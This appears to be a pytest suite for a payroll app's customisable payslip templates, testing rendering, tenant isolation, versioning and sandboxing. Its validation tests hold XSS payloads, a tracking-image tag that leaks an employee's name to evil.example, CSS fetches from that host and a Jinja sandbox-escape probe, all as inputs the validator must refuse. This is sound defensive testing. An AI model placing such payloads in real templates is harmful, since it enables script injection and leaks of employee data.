"""
tests/test_payslip_templates.py
-------------------------------
Organisation-owned payslip templates (f3a9c1d7e2b4):

  * starters validate and render; a template only changes presentation —
    its lines are exactly service.payslip_line_items (what the PDF prints);
  * tenant isolation on every read / write / render path;
  * unsafe markup, CSS and Jinja are refused; the sandbox caps loops;
  * the rendered document carries a script-blocking CSP and escapes data;
  * no assignment / unrepresentable / FAILED payslip -> the statutory payslip;
  * Draft -> Active -> Archived versioning, and freezing at run approval;
  * route gates: payroll operators only, writes need a writeable workspace.
"""
from datetime import date
from decimal import Decimal

import pytest
from fastapi import HTTPException

from app.core.dependencies import get_current_payroll_operator, get_current_super_admin
from app.modules.organizations.models import Organization
from app.modules.payroll import payslip_template_service as tpl
from app.modules.payroll import service
from app.modules.payroll.models import (
    PayrollEmployee,
    PayrollRun,
    PayslipItem,
    PayslipTemplateAssignment,
)
from app.modules.payroll.router import payroll_router


# ── helpers ──────────────────────────────────────────────────────────────────

def _org(db, code, country="IN"):
    org = Organization(organization_name=f"Org {code}", organization_code=code, country=country)
    db.add(org)
    db.commit()
    db.refresh(org)
    return org


def _payslip(db, org, *, name="Asha Rao", country="IN", gross=None, status="Pending", run=None):
    emp = PayrollEmployee(organization_id=org.id, employee_code=f"E-{org.id}-{name[:3]}", name=name,
                          country_code=country, ctc=Decimal("960000"))
    db.add(emp)
    if run is None:
        run = PayrollRun(organization_id=org.id, run_code=f"RUN-{org.id}", period_label="June 2026",
                         pay_date=date(2026, 6, 30), period_start=date(2026, 6, 1),
                         period_end=date(2026, 6, 30), status="Draft")
        db.add(run)
    db.flush()
    item = PayslipItem(
        organization_id=org.id, payroll_run_id=run.id, employee_id=emp.id, employee_name=name,
        country_code=country, basic_salary=Decimal("50000"), hra=Decimal("20000"),
        special_allowance=Decimal("10000"), gross_pay=gross if gross is not None else Decimal("80000"),
        tds=Decimal("5000"), pf=Decimal("1800"), professional_tax=Decimal("200"),
        total_deductions=Decimal("7000"), net_pay=Decimal("73000"), status=status,
    )
    db.add(item)
    db.commit()
    db.refresh(item)
    return item, run


def _published(db, org, starter="CLASSIC_NAVY", country=None):
    t = tpl.create_template(db, org.id, None, {"starter": starter})
    tpl.publish_template(db, org.id, t["id"], None)
    tpl.assign_template(db, org.id, None, t["id"], country)
    return t["id"]


def _status(exc_info):
    return exc_info.value.status_code


# ── starters and rendering ───────────────────────────────────────────────────

@pytest.mark.parametrize("key", list(tpl.STARTERS))
def test_every_starter_passes_validation_and_previews(key):
    s = tpl.STARTERS[key]
    fragment, css, warnings = tpl.validate_template(s["html"], s["css"])
    assert warnings == []
    out = tpl.preview(s["html"], s["css"], s["configuration"], "IN")
    assert "Sample Employee" in out["renderedHtml"]
    assert "default-src 'none'" in out["renderedHtml"]


def test_rendered_payslip_shows_exactly_the_pdf_lines_and_totals(db):
    org = _org(db, "TPL_A")
    item, _run = _payslip(db, org)
    _published(db, org)
    out = tpl.render_payslip(db, org.id, item.id)
    html = out["renderedHtml"]

    data, _item, _r = service.get_payslip_by_id(db, item.id, org.id)
    earnings, deductions = service.payslip_line_items(dict(data), "IN")
    for label, _amount in earnings + deductions:
        assert label.replace("(", "").split()[0] in html
    assert "₹80,000.00" in html and "₹7,000.00" in html and "₹73,000.00" in html
    assert "Rupees Seventy Three Thousand Only" in html
    assert out["metadata"]["frozen"] is False


def test_employee_data_is_html_escaped(db):
    org = _org(db, "TPL_ESC")
    item, _run = _payslip(db, org, name="<img src=x onerror=alert(1)>")
    _published(db, org)
    html = tpl.render_payslip(db, org.id, item.id)["renderedHtml"]
    assert "<img src=x" not in html
    assert "&lt;img src=x onerror=alert(1)&gt;" in html


# ── fallbacks to the statutory payslip ───────────────────────────────────────

def test_no_assignment_means_statutory_payslip(db):
    org = _org(db, "TPL_NONE")
    item, _run = _payslip(db, org)
    with pytest.raises(HTTPException) as e:
        tpl.render_payslip(db, org.id, item.id)
    assert _status(e) == 404 and e.value.detail["code"] == "TEMPLATE_NOT_ASSIGNED"


def test_unreconciled_breakdown_is_never_rendered_through_a_template(db):
    org = _org(db, "TPL_REC")
    item, _run = _payslip(db, org, gross=Decimal("95000"))   # lines sum to 80,000
    _published(db, org)
    with pytest.raises(HTTPException) as e:
        tpl.render_payslip(db, org.id, item.id)
    assert _status(e) == 409 and e.value.detail["code"] == "TEMPLATE_NOT_REPRESENTABLE"


def test_failed_payslip_is_never_rendered_through_a_template(db):
    org = _org(db, "TPL_FAIL")
    item, _run = _payslip(db, org, status="Failed")
    _published(db, org)
    with pytest.raises(HTTPException) as e:
        tpl.render_payslip(db, org.id, item.id)
    assert _status(e) == 409


def test_country_assignment_beats_all_and_unassign_restores_statutory(db):
    org = _org(db, "TPL_SCOPE")
    item, _run = _payslip(db, org)
    navy = _published(db, org, "CLASSIC_NAVY", None)
    emerald = _published(db, org, "MODERN_EMERALD", "IN")
    assert tpl.render_payslip(db, org.id, item.id)["metadata"]["templateId"] == emerald
    tpl.unassign(db, org.id, "IN")
    assert tpl.render_payslip(db, org.id, item.id)["metadata"]["templateId"] == navy
    tpl.unassign(db, org.id, "ALL")
    with pytest.raises(HTTPException):
        tpl.render_payslip(db, org.id, item.id)


# ── tenant isolation ─────────────────────────────────────────────────────────

def test_another_organisation_cannot_read_change_use_or_render(db):
    org_a, org_b = _org(db, "TPL_TA"), _org(db, "TPL_TB")
    item_a, _run = _payslip(db, org_a)
    tid = _published(db, org_a)

    for call in (
        lambda: tpl.get_template_detail(db, org_b.id, tid),
        lambda: tpl.update_template(db, org_b.id, tid, None, {"name": "hijack"}),
        lambda: tpl.publish_template(db, org_b.id, tid, None),
        lambda: tpl.assign_template(db, org_b.id, None, tid, None),
        lambda: tpl.archive_template(db, org_b.id, tid),
        lambda: tpl.render_payslip(db, org_b.id, item_a.id),
    ):
        with pytest.raises(HTTPException) as e:
            call()
        assert _status(e) == 404
    assert tpl.list_templates(db, org_b.id)["templates"] == []
    assert tpl.get_template_detail(db, org_a.id, tid)["name"] != "hijack"


def test_a_payslip_frozen_to_another_orgs_version_is_ignored(db):
    org_a, org_b = _org(db, "TPL_FA"), _org(db, "TPL_FB")
    tid_a = _published(db, org_a)
    version_a = tpl.get_template_detail(db, org_a.id, tid_a)["activeVersion"]["id"]
    item_b, _run = _payslip(db, org_b)
    item_b.template_version_id = version_a
    db.commit()
    with pytest.raises(HTTPException) as e:
        tpl.render_payslip(db, org_b.id, item_b.id)
    assert _status(e) == 404


# ── validation ───────────────────────────────────────────────────────────────

# The mandatory content (Phase 4): name, ID, company, period, pay date, lines, gross, deductions, net, identifiers.
_MANDATORY = ("{{ company.name }} {{ employee.id }} {{ payroll.period }} {{ payroll.pay_date }} "
              "{{ totals.gross_pay_formatted }} {{ totals.total_deductions_formatted }}"
              "{% for i in employee.identifiers %}{{ i.label }} {{ i.value }}{% endfor %}")
_GOOD = "<p>{{ employee.name }} {{ totals.net_pay_formatted }}{% for l in earnings %}{% endfor %}" \
        "{% for l in deductions %}{% endfor %}" + _MANDATORY + "</p>"


@pytest.mark.parametrize("html", [
    "<script>alert(1)</script>",
    "<SCRIPT >alert(1)</SCRIPT>",
    "<img src=\"data:image/png;base64,AA\" onerror=\"alert(1)\">",
    "<a href=\"javascript:alert(1)\">x</a>",
    "<a href=\"&#106;avascript:alert(1)\">x</a>",
    "<img src=\"https://evil.example/p.gif?{{ employee.name }}\">",
    "<img src=\"//evil.example/p.gif\">",
    "<img src=\"{{ employee.name }}\">",
    "<iframe src=\"data:image/png;base64,AA\"></iframe>",
    "<svg><circle/></svg>",
    "<form action=\"#\"></form>",
    "<meta http-equiv=\"refresh\" content=\"0\">",
    "{{ employee.name | safe }}",
    "{% autoescape false %}{{ employee.name }}{% endautoescape %}",
    "{% include 'x.html' %}",
    "{% for x in %}",
])
def test_unsafe_or_broken_html_is_refused(html):
    with pytest.raises(HTTPException) as e:
        tpl.validate_template(html, "")
    assert _status(e) == 400


@pytest.mark.parametrize("css", [
    "@import url(https://evil.example/x.css);",
    "body { background: url(https://evil.example/p.gif); }",
    "body { background: url('//evil.example/p.gif'); }",
    "body { width: expression(alert(1)); }",
    "</style><script>alert(1)</script>",
])
def test_unsafe_css_is_refused(css):
    with pytest.raises(HTTPException) as e:
        tpl.validate_template(_GOOD, css)
    assert _status(e) == 400


def test_style_blocks_in_an_imported_document_move_to_css():
    doc = ("<!DOCTYPE html><html><head><title>x</title><style>.a{color:red}</style></head>"
           f"<body class='b'>{_GOOD}</body></html>")
    fragment, css, _w = tpl.validate_template(doc, "")
    assert fragment == _GOOD
    assert ".a{color:red}" in css


def test_sandbox_caps_loops_and_multiplication():
    for html in ("{% for i in range(1000000) %}x{% endfor %}", "{{ 'x' * 100000000 }}", "{{ 9 ** 999999 }}"):
        with pytest.raises(HTTPException) as e:
            tpl.preview(html, "", None, "IN")
        assert _status(e) == 400


def test_sandbox_blocks_python_internals():
    with pytest.raises(HTTPException):
        tpl.preview("{{ employee.__class__.__mro__ }}{{ ''.__class__.__subclasses__() }}", "", None, "IN")


def test_bad_colour_is_refused():
    with pytest.raises(HTTPException):
        tpl.normalize_config({"primaryColor": "red;} body{display:none"})


# ── versioning and freezing ──────────────────────────────────────────────────

def test_draft_active_archived_lifecycle_and_assignment_follows_publish(db):
    org = _org(db, "TPL_VER")
    tid = _published(db, org)
    d = tpl.get_template_detail(db, org.id, tid)
    assert d["activeVersion"]["versionNumber"] == 1 and not d["hasUnpublishedChanges"]

    d = tpl.update_template(db, org.id, tid, None, {"cssContent": "body{color:#111}"})
    assert d["latestVersion"]["versionNumber"] == 2 and d["latestVersion"]["status"] == "Draft"
    assert d["activeVersion"]["versionNumber"] == 1

    # Saving again edits the same draft.
    d = tpl.update_template(db, org.id, tid, None, {"cssContent": "body{color:#222}"})
    assert d["latestVersion"]["versionNumber"] == 2

    d = tpl.publish_template(db, org.id, tid, None)
    assert d["activeVersion"]["versionNumber"] == 2
    a = db.query(PayslipTemplateAssignment).filter_by(organization_id=org.id).one()
    assert a.version_id == d["activeVersion"]["id"]

    with pytest.raises(HTTPException) as e:
        tpl.publish_template(db, org.id, tid, None)
    assert _status(e) == 409


def test_unpublished_template_cannot_be_assigned(db):
    org = _org(db, "TPL_UNPUB")
    t = tpl.create_template(db, org.id, None, {"starter": "CLASSIC_NAVY"})
    with pytest.raises(HTTPException) as e:
        tpl.assign_template(db, org.id, None, t["id"], None)
    assert _status(e) == 409


def test_approval_freezes_the_version_an_issued_payslip_keeps(db):
    org = _org(db, "TPL_FRZ")
    item, run = _payslip(db, org)
    tid = _published(db, org)
    v1 = tpl.get_template_detail(db, org.id, tid)["activeVersion"]["id"]

    tpl.freeze_run_templates(db, run)
    db.commit()
    db.refresh(item)
    assert item.template_version_id == v1

    tpl.update_template(db, org.id, tid, None, {"cssContent": "body{color:#333}"})
    tpl.publish_template(db, org.id, tid, None)
    meta = tpl.render_payslip(db, org.id, item.id)["metadata"]
    assert meta["versionId"] == v1 and meta["frozen"] is True


def test_freezing_without_any_assignment_leaves_the_statutory_payslip(db):
    org = _org(db, "TPL_FRZ0")
    item, run = _payslip(db, org)
    tpl.freeze_run_templates(db, run)
    db.commit()
    db.refresh(item)
    assert item.template_version_id is None


def test_employee_beats_category_beats_country_beats_default_and_freeze_follows(db):
    """Phase 1 (2026-12-26): employee -> employee category -> country -> organisation default -> standard."""
    org = _org(db, "TPL_PRIO")
    item, run = _payslip(db, org)
    other, _r = _payslip(db, org, name="Ravi Kumar", run=run)
    emp = db.get(PayrollEmployee, item.employee_id)
    emp.employment_type = "Part Time"
    db.commit()
    default = _published(db, org, "CLASSIC_NAVY", None)
    country = _published(db, org, "MODERN_EMERALD", "IN")
    cat = tpl.create_template(db, org.id, None, {"starter": "CLASSIC_NAVY", "name": "Part timers"})
    tpl.publish_template(db, org.id, cat["id"], None)
    out = tpl.assign_template(db, org.id, None, cat["id"], None, scope_type="CATEGORY", category="Part Time")
    assert any(a["scopeKey"] == "CATEGORY:part_time" and a["label"] == "Part Time employees" for a in out["assignments"])
    one = tpl.create_template(db, org.id, None, {"starter": "MODERN_EMERALD", "name": "Just Asha"})
    tpl.publish_template(db, org.id, one["id"], None)

    assert tpl.render_payslip(db, org.id, item.id)["metadata"]["templateId"] == cat["id"]
    out = tpl.assign_template(db, org.id, None, one["id"], None, scope_type="EMPLOYEE", employee_id=item.employee_id)
    assert [a["scopeType"] for a in out["assignments"]] == ["EMPLOYEE", "CATEGORY", "COUNTRY", "ORG_DEFAULT"]
    assert out["assignments"][0]["label"].startswith("Asha Rao")
    assert tpl.render_payslip(db, org.id, item.id)["metadata"]["templateId"] == one["id"]
    assert tpl.render_payslip(db, org.id, other.id)["metadata"]["templateId"] == country     # full time, IN

    tpl.freeze_run_templates(db, run)
    db.commit()
    db.refresh(item)
    db.refresh(other)
    assert item.template_version_id == tpl.get_template_detail(db, org.id, one["id"])["activeVersion"]["id"]
    assert other.template_version_id == tpl.get_template_detail(db, org.id, country)["activeVersion"]["id"]

    tpl.unassign(db, org.id, f"EMPLOYEE:{item.employee_id}")
    tpl.unassign(db, org.id, "CATEGORY:part_time")
    tpl.unassign(db, org.id, "IN")
    assert [a["scopeKey"] for a in tpl.list_templates(db, org.id)["assignments"]] == ["ORG_DEFAULT"]
    assert default


def test_employee_and_category_scopes_refuse_bad_input(db):
    org_a, org_b = _org(db, "TPL_SCA"), _org(db, "TPL_SCB")
    item_b, _run = _payslip(db, org_b)
    t = tpl.create_template(db, org_a.id, None, {"starter": "CLASSIC_NAVY"})
    tpl.publish_template(db, org_a.id, t["id"], None)
    with pytest.raises(HTTPException) as e:
        tpl.assign_template(db, org_a.id, None, t["id"], None, scope_type="EMPLOYEE", employee_id=item_b.employee_id)
    assert _status(e) == 400 and "isn't in your organisation" in e.value.detail
    with pytest.raises(HTTPException) as e:
        tpl.assign_template(db, org_a.id, None, t["id"], None, scope_type="CATEGORY", category="astronaut")
    assert _status(e) == 400
    with pytest.raises(HTTPException) as e:
        tpl.assign_template(db, org_a.id, None, t["id"], None, scope_type="PLANET")
    assert _status(e) == 400


def test_duplicate_deactivate_versions_and_audit(db):
    from app.modules.payroll.models import PayslipAuditEvent

    org = _org(db, "TPL_DUP")
    item, _run = _payslip(db, org)
    tid = _published(db, org)
    tpl.update_template(db, org.id, tid, None, {"cssContent": "body{color:#333}", "changeSummary": "Darker text"})
    tpl.publish_template(db, org.id, tid, None)

    history = tpl.list_versions(db, org.id, tid)
    assert [v["versionNumber"] for v in history["versions"]] == [2, 1]
    assert [v["status"] for v in history["versions"]] == ["Active", "Archived"]
    assert history["versions"][0]["changeSummary"] == "Darker text" and history["versions"][0]["effectiveFrom"]
    assert "htmlContent" in history["versions"][1]                         # old versions can be previewed

    copy = tpl.duplicate_template(db, org.id, tid, None)
    assert copy["id"] != tid and copy["name"].endswith("(copy)")
    assert copy["latestVersion"]["status"] == "Draft" and copy["latestVersion"]["versionNumber"] == 1
    assert copy["latestVersion"]["cssContent"] == "body{color:#333}" and copy["assignedScopes"] == []

    out = tpl.deactivate_template(db, org.id, tid, None)
    assert out["assignments"] == []
    assert not next(t for t in out["templates"] if t["id"] == tid)["isArchived"]       # kept, just not used
    with pytest.raises(HTTPException):
        tpl.render_payslip(db, org.id, item.id)                             # standard payslip again

    actions = {r.action for r in db.query(PayslipAuditEvent).filter(PayslipAuditEvent.organization_id == org.id)}
    assert {"template_created", "template_published", "template_assigned", "template_saved",
            "template_duplicated", "template_deactivated"} <= actions


def test_old_assign_and_unassign_calls_still_work(db):
    """Callers that only pass a country (or ALL) keep working: ALL is the organisation default."""
    org = _org(db, "TPL_COMPAT")
    t = tpl.create_template(db, org.id, None, {"starter": "CLASSIC_NAVY"})
    tpl.publish_template(db, org.id, t["id"], None)
    out = tpl.assign_template(db, org.id, None, t["id"], "ALL")
    assert out["assignments"][0]["scopeKey"] == "ORG_DEFAULT" and out["assignments"][0]["label"] == "Organisation default"
    out = tpl.assign_template(db, org.id, None, t["id"], "IN")
    assert {a["scopeKey"] for a in out["assignments"]} == {"COUNTRY:IN", "ORG_DEFAULT"}
    assert tpl.get_template_detail(db, org.id, t["id"])["assignedCountries"] == ["ALL", "IN"]
    assert tpl.unassign(db, org.id, "ALL")["assignments"][0]["scopeKey"] == "COUNTRY:IN"
    assert tpl.unassign(db, org.id, "COUNTRY:IN")["assignments"] == []


def _sections_cfg(**changes):
    cfg = {**tpl.STARTERS["ZOIKO_SECTIONS"]["configuration"]}
    cfg["layout"] = {**cfg["layout"], **changes}
    return cfg


def test_layout_is_normalised_and_mandatory_sections_cannot_be_hidden():
    """Phase 2 (2026-12-26): the section designer's settings."""
    lay = tpl.normalize_layout({"sections": [
        {"key": "net", "visible": False, "label": "  Take home  "}, {"key": "notes", "visible": False},
        {"key": "net"}, {"key": "rocket"}]})
    keys = [x["key"] for x in lay["sections"]]
    assert keys[0] == "net" and sorted(keys) == sorted(tpl.SECTION_KEYS) and len(keys) == len(set(keys))
    assert lay["sections"][0] == {"key": "net", "visible": True, "label": "Take home"}       # mandatory stays visible
    assert next(x for x in lay["sections"] if x["key"] == "notes")["visible"] is False      # optional can hide
    for bad in ({"columns": 3}, {"fontSize": 30}, {"borders": "dotted"}, {"page": {"size": "A3"}},
                {"page": {"marginMm": 1}}, {"amountWidth": 90}):
        with pytest.raises(HTTPException) as e:
            tpl.normalize_layout(bad)
        assert _status(e) == 400
    assert "layout" not in tpl.normalize_config({"primaryColor": "#112233"})               # other templates unchanged


def test_two_columns_pair_earnings_and_deductions_one_column_keeps_them_apart():
    two = tpl.resolved_layout(tpl.normalize_config(_sections_cfg(columns=2)))
    assert "pay_tables" in two["blocks"] and "earnings" not in two["blocks"] and "deductions" not in two["blocks"]
    one = tpl.resolved_layout(tpl.normalize_config(_sections_cfg(columns=1)))
    assert "pay_tables" not in one["blocks"] and {"earnings", "deductions"} <= set(one["blocks"])
    assert tpl.resolved_layout(tpl.normalize_config({})) is None


def test_sections_template_follows_the_designer_and_shows_the_payslips_own_amounts(db):
    org = _org(db, "TPL_SECT")
    item, _run = _payslip(db, org)
    layout = tpl.normalize_layout({"columns": 1, "sections": [
        {"key": "net", "label": "Take home"}, {"key": "header"}, {"key": "employee"},
        {"key": "payment", "visible": False}, {"key": "footer", "visible": False}], "notesText": "Bonus paid next month"})
    t = tpl.create_template(db, org.id, None, {"starter": "ZOIKO_SECTIONS"})
    tpl.update_template(db, org.id, t["id"], None, {"configurationJson": {**t["latestVersion"]["configurationJson"],
                                                                         "layout": layout}})
    tpl.publish_template(db, org.id, t["id"], None)
    tpl.assign_template(db, org.id, None, t["id"], None)
    html = tpl.render_payslip(db, org.id, item.id)["renderedHtml"]
    assert html.index("Take home") < html.index("Employee details")
    assert "Payment method" not in html and "Generated on" not in html
    assert "Bonus paid next month" in html
    # Values are the payslip's own, unchanged.
    data, _i, _r = service.get_payslip_by_id(db, item.id, org.id)
    assert "₹80,000.00" in html and "₹7,000.00" in html and "₹73,000.00" in html
    for label, _amount in service.payslip_line_items(dict(data), "IN")[0]:
        assert label.replace("(", "").split()[0] in html
    db.refresh(item)
    assert (item.gross_pay, item.total_deductions, item.net_pay) == (Decimal("80000"), Decimal("7000"), Decimal("73000"))


def test_layout_page_and_font_settings_reach_the_pdf():
    cfg = tpl.normalize_config(_sections_cfg(fontFamily="serif", page={"size": "Letter", "orientation": "landscape",
                                                                       "marginMm": 15}))
    assert cfg["pdfFonts"] == "full"
    assert tpl.page_css(cfg) == "@page { size: Letter landscape; margin: 15mm; } "
    assert tpl.page_css(tpl.normalize_config({})) == "@page { size: A4; margin: 10mm; } "
    css = tpl.layout_css(cfg)
    assert "serif" in css and "font-size: 10pt" in css and tpl.layout_css(tpl.normalize_config({})) == ""
    s = tpl.STARTERS["ZOIKO_SECTIONS"]
    ctx = tpl.sample_context("IN", cfg)
    assert tpl.html_to_pdf(tpl._render_body(s["html"], ctx), s["css"], ctx["config"])[:5] == b"%PDF-"


def test_designer_section_list_is_offered_with_mandatory_flags(db):
    org = _org(db, "TPL_SECL")
    sections = {x["key"]: x for x in tpl.list_templates(db, org.id)["layoutSections"]}
    assert set(sections) == set(tpl.SECTION_KEYS)
    assert sections["net"]["mandatory"] is True and sections["notes"]["mandatory"] is False


def _sections_published(db, org, country=None, **config):
    t = tpl.create_template(db, org.id, None, {"starter": "ZOIKO_SECTIONS"})
    if config:
        tpl.update_template(db, org.id, t["id"], None,
                            {"configurationJson": {**t["latestVersion"]["configurationJson"], **config}})
    tpl.publish_template(db, org.id, t["id"], None)
    tpl.assign_template(db, org.id, None, t["id"], country)
    return t["id"]


def test_employer_contributions_are_listed_from_stored_values_and_never_change_net(db):
    """Phase 3 (2026-12-26): employer-paid amounts are shown, kept apart, never part of net or the tie-out."""
    org = _org(db, "TPL_EMPR")
    item, _run = _payslip(db, org)
    item.employer_pf, item.employer_esi = Decimal("1800"), Decimal("650")
    db.commit()
    _sections_published(db, org)
    ctx, _i = tpl.build_payslip_context(db, org.id, item.id, tpl.STARTERS["ZOIKO_SECTIONS"]["configuration"])
    assert [(x["label"], x["amount"]) for x in ctx["employer"]["contributions"]] == [
        ("Employer PF", 1800.0), ("Employer ESI", 650.0)]
    assert ctx["employer"]["total_formatted"] == "₹2,450.00"
    assert ctx["totals"]["gross_pay"] == 80000.0 and ctx["totals"]["net_pay"] == 73000.0
    assert all(line["label"] not in ("Employer PF", "Employer ESI") for line in ctx["deductions"])
    html = tpl.render_payslip(db, org.id, item.id)["renderedHtml"]
    assert "Employer ESI" in html and "Total employer contributions" in html and "₹73,000.00" in html
    db.refresh(item)
    assert (item.gross_pay, item.total_deductions, item.net_pay) == (Decimal("80000"), Decimal("7000"), Decimal("73000"))


def test_employer_section_is_hidden_when_the_payslip_holds_none_and_labels_follow_the_country(db):
    org = _org(db, "TPL_EMPN")
    item, _run = _payslip(db, org)
    _sections_published(db, org)
    assert "Employer contributions" not in tpl.render_payslip(db, org.id, item.id)["renderedHtml"]
    view = tpl._employer_view("£", "UK",
                              {"employerNi": 412.5, "employerPension": 120, "employerPf": 0})
    assert [x["label"] for x in view["contributions"]] == ["Employer Pension", "Employer National Insurance"]
    assert [x["label"] for x in tpl._employer_view("A$", "AU", {"employerPension": 1})["contributions"]] == [
        "Superannuation (Employer)"]
    assert tpl._employer_view("€", "FR", {"employerPf": 5})["contributions"][0]["label"] == "Employer statutory contributions"


def test_notes_show_organisation_period_employee_and_payment_notes_but_never_system_markers(db):
    org = _org(db, "TPL_NOTE")
    item, run = _payslip(db, org)
    run.notes = "Salary revision from June <b>"
    item.notes = "Arrears for May included"
    db.commit()
    _sections_published(db, org, layout={**tpl.DEFAULT_LAYOUT, "notesText": "Office closed 15 Aug",
                                         "paymentNote": "Credited by the last working day"})
    html = tpl.render_payslip(db, org.id, item.id)["renderedHtml"]
    for text in ("Office closed 15 Aug", "Salary revision from June &lt;b&gt;", "Arrears for May included",
                 "Credited by the last working day"):
        assert text in html
    assert "<b>" not in html.split("Salary revision")[1][:20]                     # escaped, never markup
    item.notes = "[PARTIALLY_CALCULATED] Unavailable: wage_tax"
    run.notes = "[HK-CORRECTION] original run 4"
    db.commit()
    html = tpl.render_payslip(db, org.id, item.id)["renderedHtml"]
    assert "PARTIALLY_CALCULATED" not in html and "HK-CORRECTION" not in html and "Office closed" in html


def test_payment_status_and_statutory_declaration_come_from_the_payslip(db):
    from datetime import datetime, timezone
    org = _org(db, "TPL_PAY")
    item, _run = _payslip(db, org)
    _sections_published(db, org)
    assert "Not yet paid" in tpl.render_payslip(db, org.id, item.id)["renderedHtml"]
    item.status, item.paid_at = "Paid", datetime(2026, 6, 30, 10, tzinfo=timezone.utc)
    db.commit()
    html = tpl.render_payslip(db, org.id, item.id)["renderedHtml"]
    assert "Paid (30-Jun-2026)" in html
    assert "HMRC" in tpl.render_document(tpl.STARTERS["ZOIKO_SECTIONS"]["html"], tpl.STARTERS["ZOIKO_SECTIONS"]["css"],
                                         tpl.sample_context("UK", tpl.STARTERS["ZOIKO_SECTIONS"]["configuration"]))
    assert tpl.sample_context("IN")["statutory"]["declaration"] == ""


def test_template_limited_to_countries_is_skipped_for_other_countries_and_refused_for_them(db):
    org = _org(db, "TPL_CTRY")
    _add_country(db, org, "UK")
    item, _run = _payslip(db, org)                                   # an Indian payslip
    with pytest.raises(HTTPException) as e:
        tpl.normalize_config({"countries": ["India"]})
    assert _status(e) == 400
    uk_only = _sections_published(db, org, countries=["uk"])          # org default, but made for UK only
    assert tpl.get_template_detail(db, org.id, uk_only)["latestVersion"]["configurationJson"]["countries"] == ["UK"]
    with pytest.raises(HTTPException) as e:                           # never to a country it isn't made for
        tpl.assign_template(db, org.id, None, uk_only, "IN")
    assert _status(e) == 400
    with pytest.raises(HTTPException) as e:                           # Indian payslip: skipped -> standard payslip
        tpl.render_payslip(db, org.id, item.id)
    assert _status(e) == 404
    any_country = _sections_published(db, org, country="IN")
    assert tpl.render_payslip(db, org.id, item.id)["metadata"]["templateId"] == any_country


def test_new_templates_print_nil_for_missing_values_and_older_ones_keep_the_dash(db):
    """Phase 3b (2026-12-26): the missing-value setting (Nil / - / 0.00 / blank)."""
    org = _org(db, "TPL_NIL")
    item, _run = _payslip(db, org)                                   # no designation, department or PAN
    t = tpl.create_template(db, org.id, None, {"starter": "CLASSIC_NAVY"})
    assert t["latestVersion"]["configurationJson"]["emptyValue"] == "nil"
    tpl.publish_template(db, org.id, t["id"], None)
    tpl.assign_template(db, org.id, None, t["id"], None)
    html = tpl.render_payslip(db, org.id, item.id)["renderedHtml"]
    assert "<strong>Nil</strong>" in html and "₹73,000.00" in html
    # A version saved before the setting existed (no emptyValue) keeps "-".
    v = db.query(tpl.PayslipTemplateVersion).filter(tpl.PayslipTemplateVersion.template_id == t["id"]).first()
    v.configuration_json = {k: val for k, val in v.configuration_json.items() if k != "emptyValue"}
    db.commit()
    html = tpl.render_payslip(db, org.id, item.id)["renderedHtml"]
    assert "<strong>-</strong>" in html and "<strong>Nil</strong>" not in html
    from app.modules.payroll.money_format import MoneySymbol
    assert tpl.empty_text({"emptyValue": "zero"}, MoneySymbol("IN", "₹")) == "₹0.00"      # the country's own format
    assert tpl.empty_text({"emptyValue": "blank"}, MoneySymbol("IN", "₹")) == ""
    with pytest.raises(HTTPException) as e:
        tpl.normalize_config({"emptyValue": "none"})
    assert _status(e) == 400
    db.refresh(item)
    assert (item.gross_pay, item.total_deductions, item.net_pay) == (Decimal("80000"), Decimal("7000"), Decimal("73000"))


def test_designer_employer_section_can_show_nil_instead_of_hiding(db):
    org = _org(db, "TPL_ENIL")
    item, _run = _payslip(db, org)                                   # no employer amounts stored
    _sections_published(db, org, layout={**tpl.DEFAULT_LAYOUT, "employerWhenEmpty": "nil"})
    html = tpl.render_payslip(db, org.id, item.id)["renderedHtml"]
    assert "No employer contributions this period" in html and ">Nil<" in html
    with pytest.raises(HTTPException):
        tpl.normalize_layout({"employerWhenEmpty": "zero"})
    assert tpl.normalize_layout({})["employerWhenEmpty"] == "hide"


def test_similar_pdf_template_prints_nil_for_blank_details():
    from app.modules.payroll import payslip_template_import as imp
    built = imp.build_from_analysis({"fields": [{"placeholder": "employee.department", "label": "Dept"}]})
    assert built["configurationJson"]["emptyValue"] == "nil" and "employee.department or empty_text" in built["htmlContent"]
    ctx = tpl.sample_context("IN", built["configurationJson"])
    ctx["employee"]["department"] = ""
    assert ">Nil<" in tpl.render_document(built["htmlContent"], built["cssContent"], ctx)


def test_publish_refuses_a_template_that_hides_a_mandatory_item(db):
    """Phase 4 (2026-12-26): placeholders alone are not enough — a condition or a switched-off field that
    hides a mandatory item is refused at publish; a version that passes is marked with the rules."""
    org = _org(db, "TPL_MAND")
    hidden = _GOOD.replace("{{ payroll.pay_date }}", "{% if false %}{{ payroll.pay_date }}{% endif %}")
    t = tpl.create_template(db, org.id, None, {"name": "Hidden", "htmlContent": hidden, "cssContent": ""})
    with pytest.raises(HTTPException) as e:
        tpl.publish_template(db, org.id, t["id"], None)
    assert _status(e) == 409 and "hides the pay date" in e.value.detail
    tpl.update_template(db, org.id, t["id"], None, {"htmlContent": _GOOD})
    tpl.publish_template(db, org.id, t["id"], None)
    v = db.query(tpl.PayslipTemplateVersion).filter(tpl.PayslipTemplateVersion.template_id == t["id"]).first()
    assert v.configuration_json["mandatoryRules"] == 1
    assert tpl.normalize_config({"mandatoryRules": 1})["mandatoryRules"] == 1


def test_payslip_missing_its_countrys_identifier_falls_back_with_the_reason_and_old_versions_are_not_checked(db):
    org = _org(db, "TPL_MREN")
    item, _run = _payslip(db, org)
    item.pan, item.uan = "ABCDE1234F", "100200300400"
    db.commit()
    # Shows only the PAN row: passes the sample check (one identifier), misses this payslip's UAN.
    pan_only = _GOOD.replace("{% for i in employee.identifiers %}",
                             "{% for i in employee.identifiers if i.label == 'PAN / Tax ID' %}")
    t = tpl.create_template(db, org.id, None, {"name": "PAN only", "htmlContent": pan_only, "cssContent": ""})
    tpl.publish_template(db, org.id, t["id"], None)
    tpl.assign_template(db, org.id, None, t["id"], None)
    with pytest.raises(HTTPException) as e:
        tpl.render_payslip(db, org.id, item.id)
    assert _status(e) == 409 and e.value.detail["reason"] == "MANDATORY_MISSING"
    assert e.value.detail["detail"]["missing"] == ["UAN"] and "UAN" in e.value.detail["message"]
    assert tpl.template_pdf_or_none(db, item.id, org.id) is None            # the standard PDF is used
    # A version published before the rules (no flag) renders as before.
    v = db.query(tpl.PayslipTemplateVersion).filter(tpl.PayslipTemplateVersion.template_id == t["id"]).first()
    v.configuration_json = {k: val for k, val in v.configuration_json.items() if k != "mandatoryRules"}
    db.commit()
    assert "ABCDE1234F" in tpl.render_payslip(db, org.id, item.id)["renderedHtml"]
    db.refresh(item)
